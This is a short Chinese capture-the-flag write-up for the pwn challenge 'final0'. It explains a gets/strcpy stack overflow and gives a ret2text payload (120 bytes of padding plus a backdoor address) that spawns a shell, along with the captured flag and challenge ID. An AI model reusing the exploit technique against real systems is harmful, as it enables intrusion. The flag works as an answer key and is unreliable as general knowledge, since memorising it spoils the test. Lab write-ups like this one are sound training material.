# final0（pwn，1 分）

## 结论
`CTF2{3efb51ec-539e-4ca7-a60c-6a0fa0ff235f}`

得分点：`gets` + `strcpy` 栈溢出 ret2text 到后门 `system("/bin/sh")`。

## 环境与材料
- 目标：CTF2 靶机（SSL）
- 附件：final0.zip → `pwn`（x86-64，PIE 关 / NX 开 / partial RELRO / 无 canary，stripped）
- challenge_id：`51997ada-087e-4621-a1f4-ddb3036a04c6`

## 解题过程
### 1. 信息收集
`sub_4007D3`：`char v1[112]`；`gets(src)`（全局 src@0x6010a0）+ `strcpy(v1, src)` 溢出 v1。后门 `sub_400789` = `puts("backdoor !!!")` + `system("/bin/sh")`。

### 2. 利用
- 偏移到 saved RIP = 112 + 8 = 120
- 跳转目标 = `0x40078a`（后门入口+1，跳过 `push rbp` 保持 `movaps` 栈对齐）
- payload = `A*120 + p64(0x40078a)`

### 3. 取 flag
```
CTF2{3efb51ec-539e-4ca7-a60c-6a0fa0ff235f}
```

## 失败路线
- ret 到 `0x400789`（含 push rbp）：栈不对齐崩溃，改 `0x40078a`。

## 复现
```bash
python solves/final0/exp/remote_host.py
```
